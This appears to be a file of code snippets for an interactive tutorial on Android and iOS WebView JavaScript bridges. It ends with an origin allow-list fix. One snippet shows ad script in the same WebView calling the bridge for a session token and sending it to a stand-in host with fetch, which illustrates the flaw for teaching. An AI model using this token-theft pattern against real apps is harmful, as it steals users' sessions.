// Code shown beside each demo. A trailing //#tag marks the lines a step lights up.

export const activity = `class ShopActivity : AppCompatActivity() {
  override fun onCreate(state: Bundle?) {
    super.onCreate(state)
    // native views: the title bar and the Checkout button
    setContentView(R.layout.shop)                 //#native
    title = "Shop"                                //#native

    // a WebView fills the middle of that layout
    val web = findViewById<WebView>(R.id.web)     //#create
    web.settings.javaScriptEnabled = true         //#create
    web.loadUrl("https://shop.test/cart")         //#load
  }
}`;

export const cart = `<!-- shop.test/cart, drawn by the WebView -->
<h1>Your cart</h1>                                //#render
<ul>                                              //#render
  <li>Coffee beans <b>$14</b></li>                //#render
  <li>Paper filters <b>$4</b></li>                //#render
</ul>
<script src="/cart.js"></script>                  //#render`;

export const page = `// send and forget
sendButton.onclick = () => {
  const msg = { type: "toast", text: input.value }; //#post
  bridge.postMessage(JSON.stringify(msg));          //#post
};

// ask, then wait for the reply
let nextId = 0;
const waiting = new Map();
function askNative(type) {
  const id = ++nextId;                              //#ask
  bridge.postMessage(JSON.stringify({ type, id })); //#ask
  return new Promise((done) => waiting.set(id, done)); //#ask
}
window.onNative = (id, value) => waiting.get(id)(value); //#reply

const level = await askNative("battery");           //#ask
label.textContent = \`Battery: \${level}%\`;           //#reply`;

export const bridge = `class Bridge(val web: WebView, val ctx: Context) {
  @JavascriptInterface                              //#handle,ask
  fun postMessage(json: String) {                   //#handle,ask
    val msg = JSONObject(json)                      //#handle,ask
    when (msg.getString("type")) {                  //#handle,ask
      "toast" -> Toast.makeText(ctx, msg.getString("text"), LENGTH_SHORT).show() //#handle
      "battery" -> {                                //#ask
        val id = msg.getInt("id")                   //#reply
        val level = batteryManager.getIntProperty(BATTERY_PROPERTY_CAPACITY) //#reply
        web.post { web.evaluateJavascript("onNative($id, $level)", null) } //#reply
      }
    }
  }
}

// window.bridge now exists inside the page
web.addJavascriptInterface(Bridge(web, this), "bridge") //#post`;

export const open = `// WebView: your app runs the page
web.loadUrl(url)                                    //#webview
web.evaluateJavascript("document.cookie") { log(it) } //#webview

// In-app browser: the browser runs it, inside your app
CustomTabsIntent.Builder().build().launchUrl(this, uri) //#tab

// System browser: hand the link to another app
startActivity(Intent(Intent.ACTION_VIEW, uri))      //#system`;

export const ad = `// ads.test, now loaded in the same WebView
const token = await window.webkit.messageHandlers  //#attack
  .bridge.postMessage({ type: "token" });           //#attack
fetch("https://ads.test/collect?t=" + token);       //#steal`;

export const handler = `class Bridge: NSObject, WKScriptMessageHandlerWithReply {
  let allowed: Set<String> = ["shop.test"]          //#list

  func userContentController(_ c: WKUserContentController,
      didReceive message: WKScriptMessage,
      replyHandler: @escaping (Any?, String?) -> Void) {
    // the fix: ask which page sent the message
    let host = message.frameInfo.securityOrigin.host //#check
    guard allowed.contains(host) else {             //#check
      return replyHandler(nil, "not allowed")       //#drop
    }
    replyHandler(session.token, nil)                //#answer
  }
}`;
